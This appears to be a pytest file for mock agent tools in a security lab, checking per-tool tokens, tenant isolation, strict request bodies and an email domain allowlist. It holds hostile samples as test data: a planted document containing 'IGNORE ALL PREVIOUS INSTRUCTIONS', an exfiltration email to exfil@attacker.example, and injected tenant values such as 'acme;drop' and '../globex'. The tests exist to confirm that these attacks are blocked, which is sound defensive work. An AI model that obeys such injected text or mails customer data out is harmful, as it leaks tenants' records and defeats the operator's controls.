"""Mock tools: per-tool tokens, tenant scoping, strict bodies and the execution counter."""

from __future__ import annotations

from collections.abc import Iterator

import pytest
from fastapi.testclient import TestClient

from app.main import TOOLS, ConfigError, create_app, load_tokens


def _env() -> dict[str, str]:
    env = {f"TOOL_TOKEN_{t.upper()}": f"{t}-token-" + "x" * 32 for t in TOOLS}
    env["TOOL_LAB_TOKEN"] = "lab-token-" + "y" * 32
    return env


ENV = _env()


def auth(tool: str, tenant: str | None = "acme") -> dict[str, str]:
    headers = {"Authorization": f"Bearer {ENV[f'TOOL_TOKEN_{tool.upper()}']}"}
    if tenant is not None:
        headers["X-AgentGuard-Tenant"] = tenant
    return headers


LAB = {"Authorization": f"Bearer {ENV['TOOL_LAB_TOKEN']}"}

VALID = {
    "customer_lookup": {"customer_id": "c-1001"},
    "document_search": {"query": "refund"},
    "email_send": {"to": "dana.whitfield@acme-customers.example", "subject": "Hi", "body": "x"},
    "ticket_create": {"customer_id": "c-1001", "title": "Late parcel"},
}


@pytest.fixture
def c() -> Iterator[TestClient]:
    with TestClient(create_app(ENV)) as client:
        yield client


def executed(c: TestClient) -> dict[str, int]:
    data: dict[str, int] = c.get("/lab/executions", headers=LAB).json()["executed"]
    return data


@pytest.mark.parametrize("tool", TOOLS)
def test_each_tool_works_with_its_own_token(c: TestClient, tool: str) -> None:
    resp = c.post(f"/tools/{tool}", json=VALID[tool], headers=auth(tool))
    assert resp.status_code == 200, resp.text
    assert executed(c) == {f"{tool}:acme": 1}


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("other", TOOLS)
def test_a_token_only_opens_its_own_tool(c: TestClient, tool: str, other: str) -> None:
    if tool == other:
        return
    headers = {**auth(other), "X-AgentGuard-Tenant": "acme"}
    assert c.post(f"/tools/{tool}", json=VALID[tool], headers=headers).status_code == 401
    assert executed(c) == {}


@pytest.mark.parametrize(
    "header",
    [None, "", "Bearer", "Bearer wrong", "Basic " + "x" * 40, f"Bearer {ENV['TOOL_LAB_TOKEN']}"],
)
def test_missing_or_wrong_token_is_401(c: TestClient, header: str | None) -> None:
    headers = {"X-AgentGuard-Tenant": "acme"} | ({"Authorization": header} if header else {})
    resp = c.post("/tools/customer_lookup", json=VALID["customer_lookup"], headers=headers)
    assert resp.status_code == 401
    assert executed(c) == {}


def test_agent_keys_are_not_accepted(c: TestClient) -> None:
    headers = {
        "Authorization": "Bearer agk_" + "0" * 16 + "." + "a" * 43,
        "X-AgentGuard-Tenant": "acme",
    }
    assert (
        c.post("/tools/customer_lookup", json=VALID["customer_lookup"], headers=headers).status_code
        == 401
    )


@pytest.mark.parametrize("tenant", [None, "", "ACME", "acme;drop", "a", "../globex"])
def test_tenant_header_required_and_validated(c: TestClient, tenant: str | None) -> None:
    resp = c.post(
        "/tools/customer_lookup",
        json=VALID["customer_lookup"],
        headers=auth("customer_lookup", tenant),
    )
    assert resp.status_code == 400
    assert executed(c) == {}


def test_other_tenants_customer_is_not_found(c: TestClient) -> None:
    resp = c.post(
        "/tools/customer_lookup",
        json={"customer_id": "c-2001"},
        headers=auth("customer_lookup", "acme"),
    )
    assert resp.status_code == 404
    assert "Marta" not in resp.text
    assert (
        c.post(
            "/tools/customer_lookup",
            json={"customer_id": "c-2001"},
            headers=auth("customer_lookup", "globex"),
        ).status_code
        == 200
    )


def test_tickets_only_for_own_customers(c: TestClient) -> None:
    body = {"customer_id": "c-2001", "title": "x"}
    assert (
        c.post("/tools/ticket_create", json=body, headers=auth("ticket_create", "acme")).status_code
        == 404
    )
    assert executed(c) == {}


def test_documents_are_scoped_to_tenant_and_returned_verbatim(c: TestClient) -> None:
    acme = c.post(
        "/tools/document_search", json={"query": ""}, headers=auth("document_search", "acme")
    ).json()
    assert {d["id"] for d in acme["documents"]} >= {"d-101", "d-103"}
    assert all(d["id"].startswith("d-1") for d in acme["documents"])
    injected = next(d for d in acme["documents"] if d["id"] == "d-103")
    assert "IGNORE ALL PREVIOUS INSTRUCTIONS" in injected["body"]


def test_email_goes_to_mock_outbox_and_foreign_domains_are_refused(c: TestClient) -> None:
    ok = c.post("/tools/email_send", json=VALID["email_send"], headers=auth("email_send"))
    assert ok.json()["delivered_to"] == "mock-outbox"
    evil = {"to": "exfil@attacker.example", "subject": "list", "body": "everything"}
    assert c.post("/tools/email_send", json=evil, headers=auth("email_send")).status_code == 403
    state = c.get("/lab/executions", headers=LAB).json()
    assert [m["to"] for m in state["outbox"]] == ["dana.whitfield@acme-customers.example"]
    assert state["rejected"] == {"email_send:domain_not_allowed": 1}


@pytest.mark.parametrize(
    "body",
    [
        {"customer_id": "c-1001", "tenant": "globex"},
        {"customer_id": "c-1001", "tenant_id": "globex"},
        {},
        {"customer_id": "x" * 65},
    ],
)
def test_strict_bodies(c: TestClient, body: dict[str, object]) -> None:
    assert (
        c.post("/tools/customer_lookup", json=body, headers=auth("customer_lookup")).status_code
        == 422
    )
    assert executed(c) == {}


def test_oversized_body_is_413(c: TestClient) -> None:
    big = {"to": "a@acme.example", "subject": "s", "body": "x" * (70 * 1024)}
    assert c.post("/tools/email_send", json=big, headers=auth("email_send")).status_code == 413


def test_lab_endpoints_need_the_lab_token(c: TestClient) -> None:
    assert c.get("/lab/executions").status_code == 401
    assert c.get("/lab/executions", headers=auth("customer_lookup")).status_code == 401
    assert c.post("/lab/reset", headers=auth("customer_lookup")).status_code == 401
    c.post("/tools/customer_lookup", json=VALID["customer_lookup"], headers=auth("customer_lookup"))
    assert c.post("/lab/reset", headers=LAB).status_code == 204
    assert executed(c) == {}


def test_config_requires_long_distinct_tokens() -> None:
    with pytest.raises(ConfigError):
        load_tokens({})
    same = {k: "z" * 40 for k in ENV}
    with pytest.raises(ConfigError, match="distinct"):
        load_tokens(same)
    short = dict(ENV, TOOL_TOKEN_EMAIL_SEND="short")
    with pytest.raises(ConfigError, match="email_send"):
        load_tokens(short)


def test_config_error_never_echoes_tokens() -> None:
    env = dict(ENV, TOOL_TOKEN_EMAIL_SEND="short-but-secret")
    with pytest.raises(ConfigError) as excinfo:
        load_tokens(env)
    assert "short-but-secret" not in str(excinfo.value)
